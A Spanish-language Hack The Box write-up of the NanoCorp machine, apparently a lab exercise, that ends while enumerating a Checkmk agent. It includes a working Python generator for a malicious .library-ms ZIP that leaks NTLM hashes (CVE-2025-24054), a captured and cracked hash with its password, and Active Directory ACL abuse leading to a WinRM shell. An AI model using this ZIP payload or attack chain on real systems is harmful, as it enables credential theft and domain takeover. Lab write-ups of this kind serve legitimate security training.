![NanoCorp](https://cdn.services-k8s.prod.aws.htb.systems/content/machines/avatar/a048c0ff-74f6-439a-be9b-fb2580aaa383.png)

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  pyhtb machine start NanoCorp
[*] Resolving name 'NanoCorp'...
[*] Starting machine ID 802...
[+] Start request sent successfully!
[*] Waiting for machine to boot...
[+] Machine is online! IP: 10.129.243.199
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  rustscan -a 10.129.243.199 --no-banner --ulimit 3000 -r 1-65535 -- -A -sCV -o Ports.txt
[~] Automatically increasing ulimit value to 3000.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open 10.129.243.199:53
Open 10.129.243.199:80
Open 10.129.243.199:88
Open 10.129.243.199:135
Open 10.129.243.199:139
Open 10.129.243.199:389
Open 10.129.243.199:445
Open 10.129.243.199:464
Open 10.129.243.199:593
Open 10.129.243.199:636
Open 10.129.243.199:3268
Open 10.129.243.199:3269
Open 10.129.243.199:5986
Open 10.129.243.199:9389
Open 10.129.243.199:56565
Open 10.129.243.199:56576
Open 10.129.243.199:56584
Open 10.129.243.199:56608
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A -sCV -o Ports.txt" on ip 10.129.243.199
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.93 ( https://nmap.org ) at 2026-11-25 18:31 CET
NSE: Loaded 155 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:31
Completed NSE at 18:31, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:31
Completed NSE at 18:31, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:31
Completed NSE at 18:31, 0.00s elapsed
Initiating Ping Scan at 18:31
Scanning 10.129.243.199 [4 ports]
Completed Ping Scan at 18:31, 0.45s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 18:31
Completed Parallel DNS resolution of 1 host. at 18:31, 0.12s elapsed
DNS resolution of 1 IPs took 0.12s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 18:31
Scanning 10.129.243.199 [18 ports]
Discovered open port 80/tcp on 10.129.243.199
Discovered open port 139/tcp on 10.129.243.199
Discovered open port 135/tcp on 10.129.243.199
Discovered open port 5986/tcp on 10.129.243.199
Discovered open port 445/tcp on 10.129.243.199
Discovered open port 3268/tcp on 10.129.243.199
Discovered open port 464/tcp on 10.129.243.199
Discovered open port 53/tcp on 10.129.243.199
Discovered open port 3269/tcp on 10.129.243.199
Discovered open port 56584/tcp on 10.129.243.199
Discovered open port 88/tcp on 10.129.243.199
Discovered open port 56565/tcp on 10.129.243.199
Discovered open port 389/tcp on 10.129.243.199
Discovered open port 56576/tcp on 10.129.243.199
Discovered open port 593/tcp on 10.129.243.199
Discovered open port 636/tcp on 10.129.243.199
Discovered open port 56608/tcp on 10.129.243.199
Discovered open port 9389/tcp on 10.129.243.199
Completed SYN Stealth Scan at 18:31, 0.76s elapsed (18 total ports)
Initiating Service scan at 18:31
Scanning 18 services on 10.129.243.199
Completed Service scan at 18:32, 60.13s elapsed (18 services on 1 host)
Initiating OS detection (try #1) against 10.129.243.199
Retrying OS detection (try #2) against 10.129.243.199
Initiating Traceroute at 18:32
Completed Traceroute at 18:32, 0.38s elapsed
Initiating Parallel DNS resolution of 2 hosts. at 18:32
Completed Parallel DNS resolution of 2 hosts. at 18:32, 0.08s elapsed
DNS resolution of 2 IPs took 0.08s. Mode: Async [#: 1, OK: 0, NX: 2, DR: 0, SF: 0, TR: 2, CN: 0]
NSE: Script scanning 10.129.243.199.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:32
NSE Timing: About 99.96% done; ETC: 18:33 (0:00:00 remaining)
Completed NSE at 18:33, 40.08s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:33
Completed NSE at 18:33, 10.96s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:33
Completed NSE at 18:33, 0.00s elapsed
Nmap scan report for 10.129.243.199
Host is up, received echo-reply ttl 127 (0.35s latency).
Scanned at 2026-11-25 18:31:48 CET for 120s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 127 Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.2.12)
|_http-title: Did not follow redirect to http://nanocorp.htb/
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-11-26 00:31:54Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: nanocorp.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: nanocorp.htb0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 127
5986/tcp  open  ssl/http      syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=dc01.nanocorp.htb
| Subject Alternative Name: DNS:dc01.nanocorp.htb
| Issuer: commonName=dc01.nanocorp.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-04-06T22:58:43
| Not valid after:  2026-04-06T23:18:43
| MD5:   2e3e1a1010b87f43dc93a4d905ef6053
| SHA-1: 4674631227cee78391b7ec001746f114d6694ea0
| -----BEGIN CERTIFICATE-----
| MIIDMDCCAhigAwIBAgIQIG1hb/WXAZBNVk/iii5EyjANBgkqhkiG9w0BAQsFADAc
| MRowGAYDVQQDDBFkYzAxLm5hbm9jb3JwLmh0YjAeFw0yNTA0MDYyMjU4NDNaFw0y
| NjA0MDYyMzE4NDNaMBwxGjAYBgNVBAMMEWRjMDEubmFub2NvcnAuaHRiMIIBIjAN
| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAvhk2VBmIaEaly06th345bTcNsYcV
| D4rgwzD861bdYfo3DYKG0XykF5u1O17P/jO7TUokAfQB2IeNTAb77ZU1iK1PdCCX
| bv6jeV+MEgsJcvCUSYdX5eEurSnDgTteegJ5APzUVgleNaFMkQi7rB9gG422AJov
| fJzCxPHm0irdfJt0cH5JRGg1+5zcm3A8FzQ1WxBS0KfmfMKCYhnFufpiUcFMtire
| azOyDb4IXFEpWuDVuPrr0O5GwWIiHlydtfY5u8+AeDaIEFHfP2qtN4T+6BEyadOT
| hdbPLxx53qFxAWVfoHjr6M9RWUHKEVmRBacBa4Jjj5VzEWt0IJM9Nq7/2QIDAQAB
| o24wbDAOBgNVHQ8BAf8EBAMCBaAwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUF
| BwMBMBwGA1UdEQQVMBOCEWRjMDEubmFub2NvcnAuaHRiMB0GA1UdDgQWBBQaIgqw
| fFwJfesMFBU9Usbf0k55ODANBgkqhkiG9w0BAQsFAAOCAQEAY84V2Zwkjqqiraun
| KN+g7VoDri61Yn4U6DnVHt2h87gJRNVPukb64oAIqbTuyVRDe9CKtQo8SDul/x/Y
| GbNu0oHXYssqx37uowexR3AwoYkg1rLiRKik1cYbjawVjCUZ8ZEL1OLsMg362uaG
| hEvxeACIwiuoEpPXNWsLr4Vx44ImHMNVEeQg3luTTE/YcaProZO+/7TkB8yj1RbT
| D2hom7Eo8cGz5hVxCsHyv+KjUkWGC/prCEZXKgO+yHwc/ZGQIYnO0gEaNWnxlal5
| hFH4guGtiqkjjSQgPdSrCSxpEE1tHssCualeYyyMtxLq/dNLNSK+uRX+/A0/F7An
| VGJ53g==
|_-----END CERTIFICATE-----
|_http-title: Not Found
| tls-alpn:
|_  http/1.1
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
56565/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
56576/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
56584/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
56608/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2016 (85%)
OS CPE: cpe:/o:microsoft:windows_server_2016
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.93%E=4%D=11/25%OT=53%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=6B071BFC%P=x86_64-pc-linux-gnu)
SEQ(SP=104%GCD=1%ISR=10B%TI=RD%II=I%TS=A)
SEQ(SP=104%GCD=1%ISR=10B%TI=I%II=I%SS=S%TS=A)
OPS(O1=M552NW8ST11%O2=M552NW8ST11%O3=M552NW8NNT11%O4=M552NW8ST11%O5=M552NW8ST11%O6=M552ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M552NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Uptime guess: 0.005 days (since Wed Nov 25 18:26:45 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Hosts: nanocorp.htb, DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   311:
|_    Message signing enabled and required
|_clock-skew: 6h59m56s
| smb2-time:
|   date: 2026-11-26T00:33:00
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 38180/tcp): CLEAN (Timeout)
|   Check 2 (port 35573/tcp): CLEAN (Timeout)
|   Check 3 (port 19290/udp): CLEAN (Timeout)
|   Check 4 (port 59343/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   367.07 ms 10.10.14.1
2   367.55 ms 10.129.243.199

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:33
Completed NSE at 18:33, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:33
Completed NSE at 18:33, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:33
Completed NSE at 18:33, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 121.34 seconds
           Raw packets sent: 106 (8.348KB) | Rcvd: 50 (2.912KB)
```

Generamos los archivos de configuración necesarios y los configuramos.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb 10.129.243.199 --generate-hosts-file hosts.txt
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb 10.129.243.199 --generate-krb5-file krb5.conf
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.243.199  445    DC01             [+] krb5 conf saved to: krb5.conf
SMB         10.129.243.199  445    DC01             [+] Run the following command to use the conf file: export KRB5_CONFIG=krb5.conf

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  cat hosts.txt | tee -a /etc/hosts
10.129.243.199     DC01.nanocorp.htb nanocorp.htb DC01

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  cp krb5.conf /etc/krb5.conf
```

Manipulando la web, nos encontramos un subdominio llamado `hire.nanocorp.htb`. Lo añadimos al `/etc/hosts`.

<img width="2524" height="1282" alt="imagen" src="https://github.com/user-attachments/assets/d071c096-0130-47ac-82dc-b18abe9a7ee4" />

Vemos que podemos añadir archivos zip. Podemos tratar de configurar uno malicioso para que podamos intentar de capturar un `NTLMv2`. 
El `CVE-2025-24054` encaja con el robo de respuestas NTLM mediante un ZIP. Afecta a Windows Explorer: un archivo .library-ms malicioso apunta a una ruta SMB y puede provocar la autenticación al extraer el ZIP o al interactuar con el archivo. Tu ZIP actual lleva un .lnk; ese acceso directo no prueba esta CVE y normalmente requiere que alguien lo abra.

```python
#!/usr/bin/env python3
import argparse
import ipaddress
import re
import zipfile
from xml.sax.saxutils import escape


def main():
    parser = argparse.ArgumentParser(
        description="Crea un ZIP con un archivo .library-ms para probar en un lab autorizado."
    )
    parser.add_argument("ip", help="IP VPN que recibirá la conexión SMB")
    parser.add_argument("--share", default="share", help="Nombre del recurso SMB")
    parser.add_argument("--nombre", default="documento", help="Nombre base del archivo")
    parser.add_argument("--salida", default="captura.zip", help="ZIP que se creará")
    args = parser.parse_args()

    ip = str(ipaddress.ip_address(args.ip))
    if not re.fullmatch(r"[A-Za-z0-9_-]{1,64}", args.share):
        parser.error("--share solo admite letras, números, _ y -")
    if not re.fullmatch(r"[A-Za-z0-9_-]{1,64}", args.nombre):
        parser.error("--nombre solo admite letras, números, _ y -")

    unc = escape(rf"\\{ip}\{args.share}")
    contenido = f"""<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>{unc}</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
"""

    with zipfile.ZipFile(args.salida, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f"{args.nombre}.library-ms", contenido)

    print(f"Creado: {args.salida} → {args.nombre}.library-ms → \\\\{ip}\\{args.share}")


if __name__ == "__main__":
    main()
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  python3 crear_zip.py 10.10.14.73 --share share --salida captura.zip
Creado: captura.zip → documento.library-ms → \\10.10.14.73\share
```

Ahora, antes de subir el archivo, ponemos `Responder` en escucha.

<img width="2520" height="1172" alt="imagen" src="https://github.com/user-attachments/assets/b4be79ea-e73a-4194-a58d-c3bf926f71ad" />

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  python3 crear_zip.py 10.10.14.73 --share share --salida captura.zip
Creado: captura.zip → documento.library-ms → \\10.10.14.73\share

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  Responder.py -I tun0
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|


[*] Sponsor this project: [USDT: TNS8ZhdkeiMCT6BpXnj4qPfWo3HpoACJwv] , [BTC: 15X984Qco6bUxaxiR8AmTnQQ5v1LJ2zpNo]

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [OFF]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [ON]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.10.14.73]
    Responder IPv6             [dead:beef:2::1047]
    Challenge set              [1122334455667788]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-XZKDW21NT24]
    Responder Domain Name      [ORVJ.LOCAL]
    Responder DCE-RPC Port     [49877]

[*] Version: Responder 3.1.7.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.243.199
[SMB] NTLMv2-SSP Username : NANOCORP\web_svc
[SMB] NTLMv2-SSP Hash     : web_svc::NANOCORP:1122334455667788:23790795ACD759174CAC84FBC48D349D:01010000000000008042EAA8327FDD0166D18C41EB682BB100000000020008004F00520056004A0001001E00570049004E002D0058005A004B0044005700320031004E0054003200340004003400570049004E002D0058005A004B0044005700320031004E005400320034002E004F00520056004A002E004C004F00430041004C00030014004F00520056004A002E004C004F00430041004C00050014004F00520056004A002E004C004F00430041004C00070008008042EAA8327FDD0106000400020000000800300030000000000000000000000000200000FB22282523D119083A402DC604A07E9BFA458A83A1B547421ADA2266D2B132120A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00370033000000000000000000
```

Una vez tenemos el hash `NTLMv2`, procederemos a crackearo.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  john --wordlist=/usr/share/wordlists/rockyou.txt web_svc.hash
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 16 OpenMP threads
Note: Passwords longer than 85 [worst case UTF-8] to 256 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
dksehdgh712!@#   (web_svc)
1g 0:00:00:01 DONE (2026-11-28 12:21) 0.5556g/s 1033Kp/s 1033Kc/s 1033KC/s domanick05..dig555
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed
```

A continuación, verificaremos que la cuenta pertenece al dominio.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb DC01.nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#'
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.243.199  445    DC01             [+] nanocorp.htb\web_svc:dksehdgh712!@#

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc ldap DC01.nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#'
LDAP        10.129.243.199  389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:nanocorp.htb) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.243.199  389    DC01             [+] nanocorp.htb\web_svc:dksehdgh712!@#
```

Tras verficar que la cuenta pertenece al dominio, procederemos a recolectar la información del dominio para poder identificar las ACL y las malas configuraciones.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  rusthound-ce -d nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' -i 10.129.243.199 -f DC01.nanocorp.htb --zip
---------------------------------------------------
Initializing RustHound-CE at 12:24:55 on 11/28/26
Powered by @g0h4n_0
---------------------------------------------------

[2026-11-28T11:24:55Z INFO  rusthound_ce] Verbosity level: Info
[2026-11-28T11:24:55Z INFO  rusthound_ce] Collection method: All
[2026-11-28T11:24:56Z INFO  rusthound_ce::ldap] Connected to NANOCORP.HTB Active Directory!
[2026-11-28T11:24:56Z INFO  rusthound_ce::ldap] Starting data collection...
[2026-11-28T11:24:57Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-11-28T11:25:02Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=nanocorp,DC=htb
[2026-11-28T11:25:02Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-11-28T11:25:23Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Configuration,DC=nanocorp,DC=htb
[2026-11-28T11:25:23Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-11-28T11:25:58Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=nanocorp,DC=htb
[2026-11-28T11:25:58Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-11-28T11:25:59Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=nanocorp,DC=htb
[2026-11-28T11:25:59Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-11-28T11:26:00Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=nanocorp,DC=htb
[2026-11-28T11:26:00Z INFO  rusthound_ce::api] Starting the LDAP objects parsing...
[2026-11-28T11:26:00Z INFO  rusthound_ce::api] Parsing LDAP objects finished!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 6 users parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 61 groups parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 2 ous parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 2 gpos parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] 73 containers parsed!
[2026-11-28T11:26:00Z INFO  rusthound_ce::json::maker::common] .//20261128122600_nanocorp-htb_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 12:26:00 on 11/28/26! Happy Graphing!
```

Ahora, subiremos la información recolectada a `Bloodhound` para verlo todo de forma gráfica.

<img width="2488" height="1180" alt="imagen" src="https://github.com/user-attachments/assets/1857bb17-d533-404e-8c9f-a61a4f528426" />

Ahora nos centraremos en el path de arriba (ya que tenemos las credenciales de `web_svc`, para poder adquirir acceso al sistema.

<img width="2498" height="392" alt="imagen" src="https://github.com/user-attachments/assets/51451d85-8655-4dd2-9839-4963c7f89471" />

Para llevarlo a cabo, hay que añadirnos al grupo de `IT_Support` y luego cambiarle la contraseña a la cuenta de `monitoring_svc`.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  bloodyAD -H DC01.nanocorp.htb -d nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' add groupMember "CN=IT_SUPPORT,CN=USERS,DC=NANOCORP,DC=HTB" "CN=WEB_SVC,CN=USERS,DC=NANOCORP,DC=HTB"
[+] CN=WEB_SVC,CN=USERS,DC=NANOCORP,DC=HTB added to CN=IT_SUPPORT,CN=USERS,DC=NANOCORP,DC=HTB

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  bloodyAD -H DC01.nanocorp.htb -d nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' set password "CN=MONITORING_SVC,OU=AD_MONITORING,DC=NANOCORP,DC=HTB" 'Cibaism01!'
[+] Password changed successfully!
```

Tras cambiar la contraseña verificamos que funcionan.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb DC01.nanocorp.htb -u 'monitoring_svc' -p 'Cibaism01!'
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.243.199  445    DC01             [-] nanocorp.htb\monitoring_svc:Cibaism01! STATUS_ACCOUNT_RESTRICTION
```

Vemos que hay una restricción de cuenta.  Microsoft define `STATUS_ACCOUNT_RESTRICTION` como credenciales válidas cuya autenticación se bloquea por una restricción de la cuenta. Vamos a tratar de solicitar un ticket TGT.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  f getTGT.py 'nanocorp.htb/monitoring_svc:Cibaism01!'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in monitoring_svc.ccache

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  export KRB5CCNAME=$(pwd)/monitoring_svc.ccache
```

A continuación, verificamos que podamos acceder por `winrm`.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  f nxc winrm DC01.nanocorp.htb --use-kcache
WINRM-SSL   DC01.nanocorp.htb 5986   DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:nanocorp.htb)
```

Nos indica que está usando SSL, por lo tanto vamos a tener que iniciar sesión usando el SSL.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  git clone https://github.com/ozelis/winrmexec.git
Cloning into 'winrmexec'...
remote: Enumerating objects: 95, done.
remote: Counting objects: 100% (95/95), done.
remote: Compressing objects: 100% (72/72), done.
remote: Total 95 (delta 43), reused 53 (delta 19), pack-reused 0 (from 0)
Receiving objects: 100% (95/95), 83.02 KiB | 1.14 MiB/s, done.
Resolving deltas: 100% (43/43), done.

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  cd winrmexec

╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp/winrmexec
╰─ >>  f python3 winrmexec.py -k -no-pass DC01.nanocorp.htb -dc-ip DC01.nanocorp.htb -ssl -port 5986
'prompt_toolkit' not installed, using built-in 'readline'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] '-target_ip' not specified, using DC01.nanocorp.htb
[*] '-url' not specified, using https://DC01.nanocorp.htb:5986/wsman
[*] using domain and username from ccache: NANOCORP.HTB\monitoring_svc
[*] '-spn' not specified, using HTTP/DC01.nanocorp.htb@NANOCORP.HTB
[*] requesting TGS for HTTP/DC01.nanocorp.htb@NANOCORP.HTB
PS C:\Users\monitoring_svc\Documents> whoami
nanocorp\monitoring_svc
```

Enumerando el sistema, en el directorio de los aplicativos instalados con arquitectura `32-bits` encontramos un programa fuera de lo común llamado `checkmk`.
```powershell
PS C:\Program Files (x86)> dir


    Directory: C:\Program Files (x86)


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          4/5/2025   4:17 PM                checkmk
d-----          5/8/2021   1:34 AM                Common Files
d-----         11/3/2025   4:13 PM                Internet Explorer
d-----          5/8/2021   2:40 AM                Microsoft
d-----          5/8/2021   1:34 AM                Microsoft.NET
d-----          5/8/2021   2:35 AM                Windows Defender
d-----         11/3/2025   4:13 PM                Windows Mail
d-----         11/3/2025   4:13 PM                Windows Media Player
d-----          5/8/2021   2:35 AM                Windows NT
d-----         11/3/2025   4:13 PM                Windows Photo Viewer
d-----          5/8/2021   1:34 AM                WindowsPowerShell
```

Este es software de monitorización de infraestructura: recopila datos de servidores, servicios y redes para mostrarlos en paneles y generar alertas. La carpeta checkmk probablemente corresponde al agente instalado en este Windows.
Vamos a revisar su instalación.
```powershell
PS C:\Program Files (x86)> Get-ChildItem 'C:\Program Files (x86)\checkmk' -Force


    Directory: C:\Program Files (x86)\checkmk


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          4/5/2025   4:42 PM                service


PS C:\Program Files (x86)> Get-ChildItem 'C:\ProgramData\checkmk' -Force


    Directory: C:\ProgramData\checkmk


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        11/28/2026  10:10 AM                agent
```

A continuación, verificaremos la configuración del agente.
```powershell
PS C:\ProgramData\checkmk\agent> cat check_mk.user.example.yml
# Copyright (C) 2019 tribe29 GmbH - License: GNU General Public License v2
# This file is part of Checkmk (https://checkmk.com). It is subject to the terms and
# conditions defined in the file COPYING, which is part of this source code package.

#
# User Check MK configuration file
#

# The Agent will accept YML-File as a valid configuration file
# only when the section global is presented

# $CUSTOM_PLUGINS_PATH$  -> is ProgramData/checkmk/agent/plugins
# $BUILTIN_PLUGINS_PATH$ -> is Program Files(x86)/checkmk/service/plugins
